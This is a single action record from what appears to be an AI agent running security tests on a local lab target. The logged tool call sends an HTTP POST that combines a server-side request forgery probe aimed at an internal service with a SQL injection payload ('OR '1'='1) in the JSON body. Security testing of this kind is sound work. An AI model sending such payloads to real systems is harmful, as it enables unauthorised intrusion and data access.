# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API对JSON body的响应差异","directly_call_identifier":"ssrf_validation_json_inject","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"sku\":\"test' OR '1'='1\"}","headers":"Content-Type: application/json","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"ssrf_validation_json_inject","op":"done"}]}
```

